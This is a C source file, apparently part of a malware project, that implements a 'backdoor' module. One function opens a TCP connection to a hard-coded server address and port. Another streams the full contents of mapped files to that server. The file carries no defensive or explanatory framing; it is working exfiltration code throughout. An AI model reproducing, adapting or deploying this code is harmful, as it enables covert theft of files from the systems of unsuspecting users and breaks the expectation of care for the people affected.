#include "d34th.h"

#include <arpa/inet.h>
#include <sys/socket.h> // AF_INET, SOCK_STREAM, send(), socket()

#include <string.h>
#include <unistd.h> // close()

int backdoor_init(t_backdoor *ctx)
{
	int sockfd;
	struct sockaddr_in server;

	LOG("[*] Creating TCP socket\n");

	sockfd = socket(AF_INET, SOCK_STREAM, 0);
	if (sockfd < 0) {
		LOG("[!] Failed to create TCP socket\n");
		return (1);
	}

	memset(&server, 0, sizeof(server));
	server.sin_family = AF_INET;
	server.sin_port = htons(PORT);

	LOG("[*] Configuring server address\n");

	if (inet_pton(AF_INET, ADDRESS, &server.sin_addr.s_addr) < 0) {
		LOG("[!] Failed to configure server address\n");
		close(sockfd);
		return (1);
	}

	LOG("[*] Connecting to server\n");

	if (connect(sockfd, (struct sockaddr *)&server, sizeof(server)) < 0) {
		LOG("[!] Failed to connect to server\n");
		close(sockfd);
		return (1);
	}

	LOG("[+] Connected to server\n");

	ctx->sockfd = sockfd;
	return (0);
}

void backdoor_run(t_backdoor *ctx, t_file *file)
{
	size_t total;
	ssize_t sent;

	LOG("[*] Sending file '%s' to server\n", file->path);

	total = 0;
	while (total < file->size) {
		sent = send(ctx->sockfd, file->map + total,
		            file->size - total, 0);
		if (sent <= 0) {
			LOG("[!] Failed to send file '%s' to server\n",
			    file->path);
			return ;
		}
		total += sent;
	}

	LOG("[+] File '%s' sent to server\n", file->path);
}

void backdoor_close(t_backdoor *ctx)
{
	close(ctx->sockfd);
}
